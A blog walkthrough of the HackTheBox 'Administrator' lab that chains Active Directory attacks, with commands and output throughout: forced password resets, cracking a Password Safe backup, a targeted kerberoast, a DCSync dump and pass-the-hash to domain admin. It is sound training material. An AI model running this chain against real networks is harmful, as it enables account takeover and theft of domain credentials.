---
title: "Hackthebox Administrator Walkthrough"
description: "Hackthebox Administrator Walkthrough"
date: 2026-11-25 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Administrator,Walkthrough,Windows]
image :
    path : /assets/img/administrator/banner.png
---

- Administrator is a Windows Medium Level Machine . we are given a starting foothold and from there it is a pure active directory chain . we walk from one user to the next through forced password resets , pull a Password Safe backup off FTP , crack it , kerberoast our way to a user that has DCSync , and finally dump the ntds to become the domain Administrator .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- kicking things off with nmap .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Administrator]
└─$ nmap -sC -sV -p- 10.129.11.18 --min-rate=5000 -oN administrator.nmap
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb)
445/tcp   open  microsoft-ds?
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC; OS: Windows
```

- a domain controller for administrator.htb with FTP and winrm exposed . we are handed the creds Olivia:ichliebedich , so i confirmed them against ldap and had a look at the shares and the user list .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Administrator]
└─$ nxc ldap 10.129.11.18 -u Olivia -p ichliebedich                     
LDAP        10.129.11.18    389    DC               [+] administrator.htb\Olivia:ichliebedich 
```

```
olivia
michael
benjamin
emily
ethan
alexander
emma
```

- then i ran bloodhound as Olivia to map the domain and figure out where these rights lead .

```
┌──(kali㉿kali)-[~/…/Hackthebox/Labs/Administrator/ad]
└─$ bloodhound-python -u Olivia -p ichliebedich -ns 10.129.11.18 -d administrator.htb -c all
```

![](/assets/img/administrator/20251216222713.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- bloodhound showed that Olivia has GenericAll over michael , and michael in turn has control over benjamin . that is a neat little chain of forced password resets . so first i reset michael's password using bloodyAD .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Administrator]
└─$ bloodyAD --host "10.129.11.18" -d "administrator.htb" -u "Olivia" -p "ichliebedich" set password "michael" "Password@1"
[+] Password changed successfully!
```

![](/assets/img/administrator/20251216223440.png)

- with michael under our control we follow the next edge and reset benjamin's password the same way . benjamin is the user that matters because he has access to the FTP service .

![](/assets/img/administrator/20251216223804.png)

![](/assets/img/administrator/20251216224140.png)

- logging into FTP as benjamin i found a Password Safe backup file waiting there .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Administrator]
└─$ ftp 10.129.11.18                                                
Name (10.129.11.18:kali): benjamin
230 User logged in.
ftp> ls
10-05-24  08:13AM                  952 Backup.psafe3
ftp> mget Backup.psafe3
```

- a .psafe3 file is a Password Safe database . hashcat has a mode for it ( 5200 ) so i threw it at rockyou .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Administrator]
└─$ hashcat -m 5200 Backup.psafe3 /usr/share/wordlists/rockyou.txt
Backup.psafe3:tekieromucho                                
Status...........: Cracked
```

```
Backup.psafe3:tekieromucho
```

- i opened the database in the pwsafe client with that master password and it gave up a set of records for alexander , emily and emma .

```
| Name            | Username  | Password                       |
| --------------- | --------- | ------------------------------ |
| Alexander Smith | alexander | UrkIbagoxMyUGw0aPlj9B0AXSea4Sw |
| Emily Rodriguez | emily     | UXLCI5iETUsIBoFVTj8yQFKoHjXmb  |
| Emma Johnson    | emma      | WwANQWnmJnGV07WQN8bMS7FMAbjNur |
```

![](/assets/img/administrator/20251216225846.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- back in bloodhound i checked what these three users can do , and emily has a GenericWrite over ethan . that lets me run a targeted kerberoast , where i add an SPN to ethan on the fly , request a service ticket and then strip the SPN back off . before that i had to fix the clock skew with the DC or kerberos would refuse me .

```
┌──(kali㉿kali)-[~/…/Hackthebox/Labs/Administrator/targetedKerberoast]
└─$ python3 fixtime.py -u 10.129.11.18
[+] Time synced successfully
```

```
┌──(kali㉿kali)-[~/…/Hackthebox/Labs/Administrator/targetedKerberoast]
└─$ ./targetedKerberoast.py --dc-ip '10.129.11.18' -v -d 'administrator.htb' -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
[+] Printing hash for (ethan)
$krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator.htb/ethan*$...
```

- cracking the TGS with mode 13100 gave me ethan's password .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Administrator]
└─$ hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt
$krb5tgs$23$*ethan$ADMINISTRATOR.HTB$...:limpbizkit
Status...........: Cracked
```

```
ethan:limpbizkit
```

- and ethan is the jackpot . bloodhound showed ethan holds DCSync rights over the domain , which means i can ask the DC to replicate every secret it has . secretsdump does exactly that .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Administrator]
└─$ impacket-secretsdump ethan:limpbizkit@10.129.11.18
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3dc553ce4b9fd20bd016e098d2d2fd2e:::
...
```

![](/assets/img/administrator/20251216232629.png)

- with the Administrator NT hash i pass it over winrm and take the box .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Administrator]
└─$ evil-winrm -i 10.129.11.18 -u administrator -H 3dc553ce4b9fd20bd016e098d2d2fd2e
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

- the user flag along the way is read from the shell of whichever user owns it once we have winrm access , and with the administrator hash both flags are ours .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
